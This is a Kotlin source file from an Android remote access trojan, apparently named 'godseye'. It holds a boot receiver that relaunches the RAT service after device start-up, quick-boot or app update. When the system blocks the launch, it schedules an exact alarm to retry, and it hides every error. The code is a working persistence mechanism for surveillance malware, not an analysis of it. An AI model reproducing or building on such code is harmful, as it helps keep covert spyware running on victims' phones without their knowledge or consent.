package com.godseye.rat

import android.app.AlarmManager
import android.app.PendingIntent
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Build

class BootReceiver : BroadcastReceiver() {

    private val BOOT_ACTIONS = setOf(
        Intent.ACTION_BOOT_COMPLETED,
        Intent.ACTION_LOCKED_BOOT_COMPLETED,
        Intent.ACTION_MY_PACKAGE_REPLACED,
        "android.intent.action.QUICKBOOT_POWERON",
        "com.htc.intent.action.QUICKBOOT_POWERON"
    )

    override fun onReceive(ctx: Context, intent: Intent) {
        if (intent.action !in BOOT_ACTIONS) return

        Config.load(ctx)
        if (!Config.ready()) return

        startSvc(ctx)
    }

    private fun startSvc(ctx: Context) {
        val svc = Intent(ctx, RatService::class.java)
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                ctx.startForegroundService(svc)
            } else {
                ctx.startService(svc)
            }
        } catch (_: Throwable) {
            // OEM killed it — schedule via AlarmManager
            try {
                val pi = PendingIntent.getService(
                    ctx, 2, svc,
                    PendingIntent.FLAG_ONE_SHOT or PendingIntent.FLAG_IMMUTABLE
                )
                val am = ctx.getSystemService(Context.ALARM_SERVICE) as AlarmManager
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    am.setExactAndAllowWhileIdle(AlarmManager.RTC_WAKEUP,
                        System.currentTimeMillis() + 8_000L, pi)
                } else {
                    am.setExact(AlarmManager.RTC_WAKEUP,
                        System.currentTimeMillis() + 8_000L, pi)
                }
            } catch (_: Throwable) { }
        }
    }
}
